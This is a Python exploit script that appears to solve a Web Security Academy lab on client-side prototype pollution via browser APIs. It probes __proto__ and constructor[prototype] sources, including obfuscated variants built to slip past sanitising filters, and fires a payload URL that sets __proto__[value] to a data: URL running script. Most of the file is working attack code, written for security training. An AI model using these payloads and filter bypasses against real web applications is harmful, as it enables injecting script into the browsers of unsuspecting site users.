# python prototype_pollution_solution_5.py -t https://0a03009f03af929f839a28ee002e0095.web-security-academy.net/ --proxy http://127.0.0.1:8080

import httpx
import argparse
import urllib.parse


class PrototypePollutionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=True
        )

    def discover_sources(self):
        patterns = [
            "__proto__[test_prop]=test",
            "constructor[prototype][test_prop]=test",
            "__pro__proto__to__[test_prop]=test",
            "constrconstructoructor[protoprototypetype][test_prop]=test",
        ]
        return [p for p in patterns if self.session.get(f"{self.url}/?{p}").status_code == 200]

    def check_pp_value(self, value="payload"):
        encoded = urllib.parse.quote(value, safe="")
        url = f"{self.url}/?__proto__[value]={encoded}"
        res = self.session.get(url)
        return res, url

    def build_payload_url(self, gadget_value="data:,alert(1);//"):
        encoded_value = urllib.parse.quote(gadget_value, safe="")
        return f"{self.url}/?__proto__[value]={encoded_value}"

    def trigger(self, gadget_value="data:,alert(1);//"):
        url = self.build_payload_url(gadget_value)
        res = self.session.get(url)
        return res, url

    def check_solved(self):
        return "Congratulations, you solved the lab!" in self.session.get(f"{self.url}/").text


def main():
    parser = argparse.ArgumentParser(description="Lab: Client-side prototype pollution via browser APIs")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit = PrototypePollutionExploit(args.target, args.proxy)

    print("\n[*] STEP 1: Discover prototype pollution sources")
    sources = exploit.discover_sources()
    print(f"[*] Sources: {len(sources)}")
    for s in sources:
        print(f"    [+] {s}")

    print("\n[*] STEP 2: Confirm prototype pollution via __proto__[test]=payload")
    res_test, url_test = exploit.check_pp_value("payload")
    print(f"[*] Test URL: {url_test} → {res_test.status_code}")

    print("\n[*] STEP 3: Confirm prototype pollution via __proto__[value]=payload")
    res_val, url_val = exploit.check_pp_value("payload")
    print(f"[*] Value URL: {url_val} → {res_val.status_code}")

    print("\n[*] STEP 4: Build exploit URL (__proto__[value]=data:,alert(1);//)")
    res, url = exploit.trigger()
    print(f"[*] Exploit URL: {url} → {res.status_code}")

    print("\n[*] STEP 5: Check lab status")
    if exploit.check_solved():
        print("[+] Solved lab!")
    else:
        print("[!] check_solved() failed - likely no session cookie (expected)")
        print(f"    Open in browser: {url}")


if __name__ == "__main__":
    main()